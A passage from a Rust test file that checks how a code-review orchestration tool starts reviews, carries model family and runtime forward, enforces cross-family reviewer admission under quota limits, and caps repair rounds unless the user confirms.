        ("gpt-6.2-sol", Some("openai")),
        ("verifier-swarm", None),
    ] {
        let mut expected_params = json!({
            "kind": "packet",
            "head": HEAD,
            "base": BASE,
            "repository": "owner/repo",
            "pull_request": 12,
            "model": model,
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
        });
        if let Some(fam) = expected_family {
            expected_params["family"] = json!(fam);
        }
        let apply_step = apply(
            "start_unit_review",
            format!(
                "rv-start-{}",
                &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
            ),
            expected_params,
        );
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr(HEAD, "OPEN", "main"),
            apply_step,
        ]);
        let mut req = start_request();
        req["model"] = json!(model);
        let (v, code) = execute(&mut s, "start", &req).unwrap();
        assert_eq!(code, 0, "{model}: {v}");
        assert!(
            s.calls[1].2["parameters"].get("runtime").is_none(),
            "{model}: runtime must stay absent"
        );
        s.finish();
    }

    // 2. Unit-less carry-forward copies `runtime` and `family` from the carried review.
    let repo = TempRepo::new("carry-family");
    repo.git(&["checkout", "--quiet", "-b", "feat/cf"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain move\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/cf"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-h1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "gemini-4-neon-high",
            "effort": "high",
            "runtime": "agy",
            "family": "google",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let new_id = json!({
        "object_type": "review",
        "namespace": {"instance": "vps://palantirkc", "account": "root"},
        "native_key": "rev-h2",
    });
    let start_req = format!(
        "rv-carry-start-{}",
        &hash(format!("rev-h1\n{h2}").as_bytes())[..40]
    );
    let close_req = format!(
        "rv-carry-close-{}",
        &hash(format!("rev-h2\n{report_hash}").as_bytes())[..40]
    );
    let mut start_step = apply(
        "start_unit_review",
        start_req,
        json!({
            "kind": "packet",
            "head": h2,
            "base": b1,
            "repository": "owner/repo",
            "pull_request": 12,
            "model": "gemini-4-neon-high",
            "effort": "high",
            "runtime": "agy",
            "family": "google",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
        }),
    );
    start_step.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "applied", "edits": [{"change": "initial", "id": new_id}]},
    }))
    .unwrap();
    let close_step = apply(
        "close_unit_review",
        close_req,
        json!({
            "review": new_id,
            "verdict": "accept",
            "report": REPORT,
            "report_sha256": report_hash,
        }),
    );
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![prior]),
        start_step,
        close_step,
        status_on(&h2, "success", "review rev-h2 accept"),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let (ans, code) = execute(&mut s, "start", &req).unwrap();
    assert_eq!(code, 0, "{ans}");
    assert_eq!(ans["outcome"], "carried");
    s.finish();
}

// spec: specs/ap/review.md#R5
// spec: specs/ap/merge.md#R2
#[test]
fn start_records_author_family_and_unitless_carry_copies_it() {
    let prompt_hash = hash(b"Review this head\n");
    let report_hash = hash(VERDICT);

    // 1. Valid `author_family` values are recorded on `start_unit_review`.
    for af in ["anthropic", "google", "openai"] {
        let expected_params = json!({
            "kind": "packet",
            "head": HEAD,
            "base": BASE,
            "repository": "owner/repo",
            "pull_request": 12,
            "model": "opus",
            "family": "anthropic",
            "author_family": af,
            "effort": "high",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
        });
        let apply_step = apply(
            "start_unit_review",
            format!(
                "rv-start-{}",
                &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
            ),
            expected_params,
        );
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr(HEAD, "OPEN", "main"),
            apply_step,
        ]);
        let mut req = start_request();
        req["model"] = json!("opus");
        req["author_family"] = json!(af);
        let (v, code) = execute(&mut s, "start", &req).unwrap();
        assert_eq!(code, 0, "{af}: {v}");
        s.finish();
    }

    // 2. Malformed `author_family` is refused `invalid_input` before any call.
    for bad in [
        json!(""),
        json!("claude"),
        json!("meta"),
        json!(42),
        json!(null),
    ] {
        let mut s = Script::new(vec![]);
        let mut req = start_request();
        req["author_family"] = bad.clone();
        refusal(&mut s, "start", &req, "invalid_input", "author_family");
    }

    // 3. Unit-less carry-forward copies `author_family` alongside `runtime` and `family`.
    let repo = TempRepo::new("carry-author-family");
    repo.git(&["checkout", "--quiet", "-b", "feat/af"]);
    repo.write("a.txt", "base a\npr change\n");
    repo.git(&["add", "a.txt"]);
    repo.git(&["commit", "--quiet", "-m", "pr change"]);
    let h1 = repo.rev("HEAD");

    repo.git(&["checkout", "--quiet", "main"]);
    repo.write("b.txt", "base b\nmain move\n");
    repo.git(&["add", "b.txt"]);
    repo.git(&["commit", "--quiet", "-m", "main move"]);
    let b1 = repo.rev("HEAD");
    repo.set_origin("main", &b1);

    repo.git(&["checkout", "--quiet", "feat/af"]);
    repo.git(&["merge", "--quiet", "--no-edit", "main"]);
    let h2 = repo.rev("HEAD");

    let prior = review_obj(
        "rev-af1",
        json!({
            "status": "closed",
            "kind": "packet",
            "verdict": "accept",
            "repository": "owner/repo",
            "pull_request": 12,
            "head": h1,
            "model": "opus",
            "effort": "high",
            "runtime": "claude",
            "family": "anthropic",
            "author_family": "google",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
            "report": REPORT,
            "report_sha256": report_hash,
            "closed_at": "2026-12-09T08:00:00Z",
        }),
    );
    let new_id = json!({
        "object_type": "review",
        "namespace": {"instance": "vps://palantirkc", "account": "root"},
        "native_key": "rev-af2",
    });
    let start_req = format!(
        "rv-carry-start-{}",
        &hash(format!("rev-af1\n{h2}").as_bytes())[..40]
    );
    let close_req = format!(
        "rv-carry-close-{}",
        &hash(format!("rev-af2\n{report_hash}").as_bytes())[..40]
    );
    let mut start_step = apply(
        "start_unit_review",
        start_req,
        json!({
            "kind": "packet",
            "head": h2,
            "base": b1,
            "repository": "owner/repo",
            "pull_request": 12,
            "model": "opus",
            "effort": "high",
            "runtime": "claude",
            "family": "anthropic",
            "author_family": "google",
            "prompt": PROMPT,
            "prompt_sha256": prompt_hash,
        }),
    );
    start_step.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "applied", "edits": [{"change": "initial", "id": new_id}]},
    }))
    .unwrap();
    let close_step = apply(
        "close_unit_review",
        close_req,
        json!({
            "review": new_id,
            "verdict": "accept",
            "report": REPORT,
            "report_sha256": report_hash,
        }),
    );
    let mut s = Hybrid::new(vec![
        pr(&h2, "OPEN", "main"),
        search_reviews(vec![prior]),
        start_step,
        close_step,
        status_on(&h2, "success", "review rev-af2 accept"),
    ]);
    let req = json!({
        "repository": "owner/repo",
        "pull_request": 12,
        "head": h2,
        "base": b1,
        "worktree": repo.path_str(),
        "carry_forward": true,
    });
    let (ans, code) = execute(&mut s, "start", &req).unwrap();
    assert_eq!(code, 0, "{ans}");
    assert_eq!(ans["outcome"], "carried");
    s.finish();
}

/// A policy with `routing.cross_family` `cross` (absent when `None`) and a `quota_routing` of two tiers: Claude's own
/// model (account `/scratch/a`) and one of the openai family read through account `/scratch/o`.
fn admission_policy(cross: Option<bool>) -> Value {
    let mut p = json!({"models": {"allowed": ["opus", "gpt-6.2-sol"], "never": []},
        "accounts": {"claude": ["/scratch/a"], "claude/gpt-6.2-sol": ["/scratch/o"]},
        "routing": {},
        "quota_routing": {"min_remaining_percent": 15, "tiers": {"large": [
            {"runtime": "claude", "model": "opus", "effort": "high"},
            {"runtime": "claude", "model": "gpt-6.2-sol", "effort": "high"}]}}});
    if let Some(cross) = cross {
        p["routing"]["cross_family"] = json!(cross);
    }
    p
}
/// The one `ont search` of `run` of the quota snapshot: the other family's account `o` has used `used` (a fraction).
fn quota_search(used: Option<f64>) -> Step {
    let objects: Vec<Value> = used
        .map(|used| {
            let at = "2026-11-14T09:00:00Z";
            let limit = json!({"window": "five_hour", "utilization": used}).to_string();
            let field = |v: &str| json!({"kind": "value", "value": v});
            json!({"id": id("run"), "head": {"fields": {
                "account": field("o"), "ended_at": field(at), "limit": field(&limit)}}})
        })
        .into_iter()
        .collect();
    step(
        "ont",
        "search",
        json!({"object_type": "run", "where": {"all": [
            {"eq": ["runtime", "claude"]}, {"ge": ["started_at", "2026-11-06T09:30:00Z"]}]},
            "limit": 15}),
        json!({"status": "ok", "result": {"basis": {"qualified": true}, "objects": objects,
            "continuation": null}}),
    )
}
/// The `start_unit_review` apply of `start_request` with `model`, its `family` and the `extra` members.
fn admission_apply(model: &str, family: &str, extra: Value) -> Step {
    let prompt_hash = hash(b"Review this head\n");
    let mut parameters = json!({"kind":"packet","head":HEAD,"base":BASE,"repository":"owner/repo","pull_request":12,"model":model,"family":family,"effort":"high","prompt":PROMPT,"prompt_sha256":prompt_hash});
    for (k, v) in extra.as_object().unwrap() {
        parameters[k] = v.clone();
    }
    apply(
        "start_unit_review",
        format!(
            "rv-start-{}",
            &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
        ),
        parameters,
    )
}
fn admission_request(model: &str, author_family: Option<&str>) -> Value {
    let mut r = start_request();
    r["model"] = json!(model);
    if let Some(f) = author_family {
        r["author_family"] = json!(f);
    }
    r
}

/// One `ont search` of `run` returning arbitrary `(account_basename, utilization)` Claude observations.
fn quota_search_accounts(rows: &[(&str, f64)]) -> Step {
    let at = "2026-11-14T09:00:00Z";
    let field = |v: &str| json!({"kind": "value", "value": v});
    let objects: Vec<Value> = rows
        .iter()
        .map(|(acct, used)| {
            let limit = json!({"window": "five_hour", "utilization": used}).to_string();
            json!({"id": id("run"), "head": {"fields": {
                "account": field(acct), "ended_at": field(at), "limit": field(&limit)}}})
        })
        .collect();
    step(
        "ont",
        "search",
        json!({"object_type": "run", "where": {"all": [
            {"eq": ["runtime", "claude"]}, {"ge": ["started_at", "2026-11-06T09:30:00Z"]}]},
            "limit": 15}),
        json!({"status": "ok", "result": {"basis": {"qualified": true}, "objects": objects,
            "continuation": null}}),
    )
}

// spec: specs/ap/review.md#R6
#[test]
fn start_enforces_cross_family_and_measured_quota_fail_closed() {
    let policy = admission_policy(Some(true));
    // Cross-family review (`opus` vs `openai`) with measured healthy account `/scratch/a` (60% remaining):
    // succeeds with no `same_family_admitted`.
    let mut s = Script::new(vec![
        quota_search_accounts(&[("a", 0.40)]),
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        admission_apply("opus", "anthropic", json!({"author_family": "openai"})),
    ])
    .with_policy(&policy);
    assert_eq!(
        execute(&mut s, "start", &admission_request("opus", Some("openai")))
            .unwrap()
            .1,
        0
    );
    s.finish();

    // Cross-family review with optional `account` matching healthy configured account: succeeds.
    let mut req_acct = admission_request("opus", Some("openai"));
    req_acct["account"] = json!("/scratch/a");
    let mut s = Script::new(vec![
        quota_search_accounts(&[("a", 0.40)]),
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        admission_apply("opus", "anthropic", json!({"author_family": "openai"})),
    ])
    .with_policy(&policy);
    assert_eq!(execute(&mut s, "start", &req_acct).unwrap().1, 0);
    s.finish();

    // Cross-family review with multi-account pool: healthy second account passes without `account`,
    // while specifying the exhausted first account via `account` fails closed `cross_family_unavailable`.
    let mut multi_policy = admission_policy(Some(true));
    multi_policy["accounts"]["claude"] = json!(["/scratch/a", "/scratch/b"]);
    let mut s = Script::new(vec![
        quota_search_accounts(&[("a", 0.95), ("b", 0.25)]),
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        admission_apply("opus", "anthropic", json!({"author_family": "openai"})),
    ])
    .with_policy(&multi_policy);
    assert_eq!(
        execute(&mut s, "start", &admission_request("opus", Some("openai")))
            .unwrap()
            .1,
        0
    );
    s.finish();

    let mut req_exhausted_acct = admission_request("opus", Some("openai"));
    req_exhausted_acct["account"] = json!("/scratch/a");
    let mut s = Script::new(vec![quota_search_accounts(&[("a", 0.95), ("b", 0.25)])])
        .with_policy(&multi_policy);
    s.files.remove(PROMPT);
    refusal(
        &mut s,
        "start",
        &req_exhausted_acct,
        "cross_family_unavailable",
        "model",
    );

    // Explicit `account` not configured for model fails closed without probing.
    let mut req_unknown_acct = admission_request("opus", Some("openai"));
    req_unknown_acct["account"] = json!("/scratch/not-configured");
    let mut s = Script::new(vec![]).with_policy(&policy);
    s.files.remove(PROMPT);
    refusal(
        &mut s,
        "start",
        &req_unknown_acct,
        "cross_family_unavailable",
        "model",
    );

    // Malformed optional `account` refuses `invalid_input` (field `account`).
    for bad in [json!(""), json!("   "), json!(42)] {
        let mut req_bad = admission_request("opus", Some("openai"));
        req_bad["account"] = bad;
        let mut s = Script::new(vec![]).with_policy(&policy);
        refusal(&mut s, "start", &req_bad, "invalid_input", "account");
    }

    // Exhausted (5% remaining), unmeasured (None), or missing `quota_routing` fails closed `cross_family_unavailable`.
    let no_quota = {
        let mut p = admission_policy(Some(true));
        p.as_object_mut().unwrap().remove("quota_routing");
        p
    };
    for (pol, steps) in [
        (&policy, vec![quota_search_accounts(&[("a", 0.95)])]),
        (&policy, vec![quota_search_accounts(&[])]),
        (&no_quota, vec![]),
    ] {
        let mut s = Script::new(steps).with_policy(pol);
        s.files.remove(PROMPT);
        refusal(
            &mut s,
            "start",
            &admission_request("opus", Some("openai")),
            "cross_family_unavailable",
            "model",
        );
    }

    // Unknown model family (`family_of(model) == None`) fails closed `cross_family_unavailable` before probing.
    let mut s = Script::new(vec![]).with_policy(&policy);
    s.files.remove(PROMPT);
    refusal(
        &mut s,
        "start",
        &admission_request("invented-model", Some("openai")),
        "cross_family_unavailable",
        "model",
    );

    // Known cross-family model outside reviewer-applicable tiers (`haiku`) fails closed
    // `cross_family_unavailable` before probing, even when configured in `policy.accounts`,
    // `policy.reviews.model`, and non-review `quota_routing.tiers.medium`.
    let mut haiku_policy = admission_policy(Some(true));
    haiku_policy["models"]["allowed"] = json!(["opus", "gpt-6.2-sol", "sonnet", "haiku"]);
    haiku_policy["accounts"]["claude/haiku"] = json!(["/scratch/a"]);
    haiku_policy["reviews"] = json!({"runtime": "claude", "model": "haiku"});
    haiku_policy["quota_routing"]["tiers"] = json!({
        "review_large": [
            {"runtime": "claude", "model": "opus", "effort": "high"},
            {"runtime": "claude", "model": "gpt-6.2-sol", "effort": "high"}
        ],
        "review_medium": [
            {"runtime": "claude", "model": "sonnet", "effort": "medium"}
        ],
        "medium": [
            {"runtime": "claude", "model": "haiku", "effort": "medium"}
        ]
    });
    let mut s = Script::new(vec![]).with_policy(&haiku_policy);
    s.files.remove(PROMPT);
    refusal(
        &mut s,
        "start",
        &admission_request("haiku", Some("openai")),
        "cross_family_unavailable",
        "model",
    );

    // With `cross_family` false and equal families the admission is recorded without a quota read.
    let mut s = Script::new(vec![
        search_reviews(vec![]),
        pr(HEAD, "OPEN", "main"),
        admission_apply(
            "opus",
            "anthropic",
            json!({"author_family": "anthropic", "same_family_admitted": true}),
        ),
    ])
    .with_policy(&admission_policy(Some(false)));
    let req = admission_request("opus", Some("anthropic"));
    assert_eq!(execute(&mut s, "start", &req).unwrap().1, 0);
    s.finish();

    // Without the member, and without a policy, nothing is recorded.
    for policy in [Some(admission_policy(None)), None] {
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr(HEAD, "OPEN", "main"),
            admission_apply("opus", "anthropic", json!({"author_family": "anthropic"})),
        ]);
        if let Some(policy) = &policy {
            s = s.with_policy(policy);
        }
        let req = admission_request("opus", Some("anthropic"));
        assert_eq!(execute(&mut s, "start", &req).unwrap().1, 0);
        s.finish();
    }

    // A review with a unit starts as on the base: no author family needed, no admission, no quota read.
    let mut s = Script::new(vec![
        pr(HEAD, "OPEN", "main"),
        admission_apply("opus", "anthropic", json!({"unit": "u-1"})),
    ])
    .with_policy(&policy);
    let mut req = admission_request("opus", None);
    req["unit"] = json!("u-1");
    assert_eq!(execute(&mut s, "start", &req).unwrap().1, 0);
    s.finish();
}

// spec: specs/ap/review.md#R6
#[test]
fn start_always_refuses_same_family_under_cross_family_without_others_short_override() {
    let policy = admission_policy(Some(true));
    let want = json!({"family": "anthropic", "author_family": "anthropic"});
    // Same-family is ALWAYS refused `review_same_family` under `cross_family: true` before any quota probe,
    // regardless of whether `quota_routing` is present or other families are short.
    let no_quota = {
        let mut p = admission_policy(Some(true));
        p.as_object_mut().unwrap().remove("quota_routing");
        p
    };
    for pol in [&policy, &no_quota] {
        let mut s = Script::new(vec![]).with_policy(pol);
        s.files.remove(PROMPT);
        let req = admission_request("opus", Some("anthropic"));
        let detail = refusal(&mut s, "start", &req, "review_same_family", "model");
        assert_eq!(detail, want);
    }
    let _ = quota_search;
}

// spec: specs/ap/review.md#R6
#[test]
fn start_requires_author_family_without_unit() {
    // `cross_family` true, a pull request, no unit and no `author_family`: `invalid_input` before any call.
    let mut s = Script::new(vec![]).with_policy(&admission_policy(Some(true)));
    let req = admission_request("opus", None);
    refusal(&mut s, "start", &req, "invalid_input", "author_family");
    assert!(s.calls.is_empty(), "{:?}", s.calls);
    // Not for `cross_family` false or absent (the base starts it).
    for cross in [Some(false), None] {
        let mut s = Script::new(vec![
            search_reviews(vec![]),
            pr(HEAD, "OPEN", "main"),
            admission_apply("opus", "anthropic", json!({})),
        ])
        .with_policy(&admission_policy(cross));
        assert_eq!(
            execute(&mut s, "start", &admission_request("opus", None))
                .unwrap()
                .1,
            0
        );
        s.finish();
    }
}

/// A packet review of pull request 12 of `owner/repo` with `verdict` and `status`, closed at `closed`.
fn pr12_review(key: &str, verdict: &str, status: &str, closed: &str) -> Value {
    review_obj(
        key,
        json!({"kind": "packet", "repository": "owner/repo", "pull_request": 12, "head": HEAD,
            "status": status, "verdict": verdict, "closed_at": closed}),
    )
}
/// Three repairs (one revoked, which still counts), an accept and an abandoned review of pull request 12; the
/// newest repair closed at 2026-11-14T08:00:00Z.
fn three_repairs() -> Vec<Value> {
    vec![
        pr12_review("r1", "repair", "closed", "2026-11-14T06:00:00Z"),
        pr12_review("r2", "repair", "revoked", "2026-11-14T07:00:00Z"),
        pr12_review("r3", "repair", "closed", "2026-11-14T08:00:00Z"),
        pr12_review("a1", "accept", "closed", "2026-11-14T08:30:00Z"),
        review_obj(
            "x1",
            json!({"kind": "packet", "repository": "owner/repo", "pull_request": 12,
            "head": HEAD, "status": "abandoned"}),
        ),
    ]
}
/// The request `request` of the store with `fields`.
fn request_get(fields: Value) -> Step {
    get("request", fields)
}

// spec: specs/ap/review.md#R7
#[test]
fn r7_a_fourth_review_after_three_repairs_needs_the_users_word() {
    // Two repairs: no cap.
    let two = three_repairs()[1..].to_vec();
    let mut s = Script::new(vec![
        search_reviews(two),
        pr(HEAD, "OPEN", "main"),
        start_apply(),
    ]);
    assert_eq!(execute(&mut s, "start", &start_request()).unwrap().1, 0);
    s.finish();
    // Three repairs, no `again`: refused before the hosting service is read, nothing applied.
    let mut s = Script::new(vec![search_reviews(three_repairs())]);
    let detail = refusal(
        &mut s,
        "start",
        &start_request(),
        "review_round_cap",
        "pull_request",
    );
    assert_eq!(
        detail,
        json!({"repairs": 3, "limit": 3, "newest": "2026-11-14T08:00:00Z"})
    );
    // `again` naming a current order of the user said after the newest repair: the review starts.
    let word = json!({"status": "current", "kind": "order", "said_at": "2026-11-14T09:00:00Z"});
    let mut r = start_request();
    r["again"] = json!("request: the user asks for one more round");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        request_get(word.clone()),
        pr(HEAD, "OPEN", "main"),
        start_apply(),
    ]);
    assert_eq!(execute(&mut s, "start", &r).unwrap().1, 0);
    s.finish();
    // Each way a request is not that word: refused `again` with the reason, nothing applied.
    let with = |extra: Value| {
        let mut w = word.clone();
        w.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        w
    };
    for (fields, why) in [
        (
            with(json!({"said_at": "2026-11-14T08:00:00Z"})),
            "said_before_the_newest_repair",
        ),
        (with(json!({"kind": "question"})), "not_the_users_word"),
        (with(json!({"status": "superseded"})), "request_not_current"),
        (with(json!({"route": "aside"})), "not_routed_here"),
    ] {
        let mut s = Script::new(vec![search_reviews(three_repairs()), request_get(fields)]);
        let detail = refusal(&mut s, "start", &r, "review_round_cap", "again");
        assert_eq!(detail["again"], why, "{detail}");
    }
    // With the request's own `intent`, the word must be routed to it, in either stored form.
    let mut ri = r.clone();
    ri["intent"] = id("intent");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        request_get(with(json!({"route": "intent", "intent": id("other")}))),
    ]);
    let detail = refusal(&mut s, "start", &ri, "review_round_cap", "again");
    assert_eq!(detail["again"], "not_routed_here");
    for routed in [
        json!({"route": "intent", "intent": id("intent")}),
        json!({"route": "subject", "subject": id("intent")}),
    ] {
        let mut a = start_apply();
        a.body["parameters"]["intent"] = id("intent");
        let mut s = Script::new(vec![
            search_reviews(three_repairs()),
            request_get(with(routed)),
            pr(HEAD, "OPEN", "main"),
            a,
        ]);
        assert_eq!(execute(&mut s, "start", &ri).unwrap().1, 0);
        s.finish();
    }
    // An `again` that is no line of text is refused before any call.
    for bad in [json!(""), json!("a\nb"), json!(7)] {
        let mut r = start_request();
        r["again"] = bad;
        let mut s = Script::new(vec![]);
        let e = execute(&mut s, "start", &r).unwrap_err();
        assert_eq!((e.code, e.field.as_str()), ("invalid_input", "again"));
        s.finish();
    }
    // A `unit` member that is null names no unit: the cap holds as for a request without one.
    let mut rn = start_request();
    rn["unit"] = Value::Null;
    let mut s = Script::new(vec![search_reviews(three_repairs())]);
    refusal(&mut s, "start", &rn, "review_round_cap", "pull_request");
}

fn id_of(kind: &str, key: &str) -> Value {
    json!({"object_type": kind, "namespace": {"instance": "vps://palantirkc", "account": "root"}, "native_key": key})
}
fn get_of(kind: &str, key: &str, fields: Value) -> Step {
    let fields: serde_json::Map<String, Value> = fields
        .as_object()
        .unwrap()
        .iter()
        .map(|(k, v)| (k.clone(), json!({"kind": "value", "value": v})))
        .collect();
    step(
        "ont",
        "get",
        json!({"id": id_of(kind, key)}),
        json!({"status": "ok", "result": {"objects": [{"id": id_of(kind, key), "head": "current", "observations": [{"revision": "current", "change": "update", "fields": fields}]}]}}),
    )
}
fn unavailable_get(kind: &str, key: &str) -> Step {
    let mut s = step(
        "ont",
        "get",
        json!({"id": id_of(kind, key)}),
        json!({"status": "refused", "code": "unavailable"}),
    );
    s.success = false;
    s
}
fn cap_question_apply(decision_key: &str, intent_key: &str, subject: &str, repairs: usize) -> Step {
    let h = &hash(decision_key.as_bytes())[..32];
    let q_key = format!("q-cap-{h}");
    let req_id = format!("rv-q-cap-{h}");
    let params = json!({
        "question": id_of("question", &q_key),
        "intent": id_of("intent", intent_key),
        "from": "ap-review",
        "to": "user",
        "class": "decision",
        "text": format!("Delegate decision {decision_key} passed the repair cap of {subject} after {repairs} repairs; confirm or revoke."),
        "default_answer": "confirm",
        "readback": format!("ont get decision {decision_key}"),
        "undo": format!("revoke review {decision_key}"),
    });
    let mut st = apply("ask_question", req_id, params);
    st.bytes = serde_json::to_vec(&json!({
        "status": "ok",
        "result": {"outcome": "applied", "edits": [{"change": "initial", "id": id_of("question", &q_key)}]},
    }))
    .unwrap();
    st
}

fn validate_start_step(parameters: Value, valid: bool, failed: &[&str]) -> Step {
    let prompt_hash = hash(b"Review this head\n");
    let request = format!(
        "rv-start-{}",
        &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
    );
    let criteria: Vec<Value> = failed
        .iter()
        .map(|code| json!({"code": code, "passed": false}))
        .collect();
    step(
        "ont",
        "action validate --client lead",
        json!({"action_type":"start_unit_review","request_id":request,"role":"lead","parameters":parameters}),
        json!({"status":"ok","result":{"valid":valid,"criteria":criteria}}),
    )
}
fn derived_start_key(agent: &str) -> String {
    let prompt_hash = hash(b"Review this head\n");
    let request = format!(
        "rv-start-{}",
        &hash(format!("example\npacket\n{HEAD}\n{prompt_hash}").as_bytes())[..40]
    );
    let input = format!("4:lead{}:{agent}{}:{request}", agent.len(), request.len());
    format!("act-rq-{}", &hash(input.as_bytes())[..32])
}

// spec: specs/ap/review.md#R7
#[test]
fn r7_delegated_decision_passes_repair_cap_and_queues_question() {
    let dec_key = "dec-cap-1";
    let del_key = "rq-del-1";
    let intent_key = "my-intent";
    let intent_id = id_of("intent", intent_key);
    let mut r = start_request();
    r["intent"] = intent_id.clone();
    r["again"] = json!(format!("{dec_key}: delegate approved one more round"));

    let valid_decision = json!({
        "kind": "approval_with_reason",
        "basis": "review-cap owner/repo#12\nmore details here",
        "intent": intent_id,
        "at": "2026-11-14T09:00:00Z",
        "request": id_of("request", del_key),
    });
    let valid_delegation = json!({
        "status": "current",
        "kind": "delegation",
        "words_verified": true,
        "route": "intent",
        "intent": intent_id,
    });
    let start_with_intent = || {
        let mut st = start_apply();
        st.body["parameters"]["intent"] = intent_id.clone();
        st
    };
    let start_params = start_with_intent().body["parameters"].clone();

    // 1. Direct decision.intent + route="intent": validates start, queues ask_question BEFORE start_unit_review.
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), true, &[]),
        cap_question_apply(dec_key, intent_key, "owner/repo#12", 3),
        start_with_intent(),
    ]);
    assert_eq!(execute(&mut s, "start", &r).unwrap().1, 0);
    s.finish();

    // Verify exact ordering: validate precedes ask_question which precedes start_unit_review.
    let actions: Vec<(&str, &str)> = s
        .calls
        .iter()
        .filter(|(p, a, _)| p == "ont" && a.first().is_some_and(|x| x == "action"))
        .map(|(_, a, b)| (a[1].as_str(), b["action_type"].as_str().unwrap()))
        .collect();
    assert_eq!(
        actions,
        vec![
            ("validate", "start_unit_review"),
            ("apply", "ask_question"),
            ("apply", "start_unit_review"),
        ]
    );

    // 2. decision.wave -> wave.intent + route="subject" + CRLF basis line.
    let mut via_wave = valid_decision.clone();
    via_wave.as_object_mut().unwrap().remove("intent");
    via_wave["wave"] = id_of("wave", "w-1");
    via_wave["basis"] = json!("review-cap owner/repo#12\r\nsecond line");
    let mut subject_delegation = valid_delegation.clone();
    subject_delegation.as_object_mut().unwrap().remove("intent");
    subject_delegation["route"] = json!("subject");
    subject_delegation["subject"] = intent_id.clone();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, via_wave),
        get_of("wave", "w-1", json!({"intent": intent_id})),
        get_of("request", del_key, subject_delegation),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), true, &[]),
        cap_question_apply(dec_key, intent_key, "owner/repo#12", 3),
        start_with_intent(),
    ]);
    assert_eq!(execute(&mut s, "start", &r).unwrap().1, 0);
    s.finish();

    // 3. question_exists alone is idempotent and proceeds to start_unit_review.
    let mut exists_q = cap_question_apply(dec_key, intent_key, "owner/repo#12", 3);
    exists_q.success = false;
    exists_q.bytes = serde_json::to_vec(&json!({
        "status": "refused",
        "code": "submission_criteria",
        "failed": ["question_exists"],
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), true, &[]),
        exists_q,
        start_with_intent(),
    ]);
    assert_eq!(execute(&mut s, "start", &r).unwrap().1, 0);
    s.finish();

    // 4. question_exists alongside another refusal code is NOT treated as idempotent.
    let mut mixed_q = cap_question_apply(dec_key, intent_key, "owner/repo#12", 3);
    mixed_q.success = false;
    mixed_q.bytes = serde_json::to_vec(&json!({
        "status": "refused",
        "code": "submission_criteria",
        "failed": ["question_exists", "intent_unknown"],
    }))
    .unwrap();
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), true, &[]),
        mixed_q,
    ]);
    let e = execute(&mut s, "start", &r).unwrap_err();
    assert_eq!((e.code, e.field.as_str()), ("store_refused", "apply"));
    s.finish();

    // 5. review_head_differs after delegated check passes queues NO question.
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(BASE, "OPEN", "main"),
    ]);
    refusal(&mut s, "start", &r, "review_head_differs", "head");

    // 6. start_unit_review invalid at validate (duplicate_running_review from another review) applies NO ask_question.
    let dkey = derived_start_key("");
    let mut s = Script::new(vec![
        search_reviews(three_repairs()),
        unavailable_get("request", dec_key),
        get_of("decision", dec_key, valid_decision.clone()),
        get_of("request", del_key, valid_delegation.clone()),
        pr(HEAD, "OPEN", "main"),
        validate_start_step(start_params.clone(), false, &["duplicate_running_review"]),
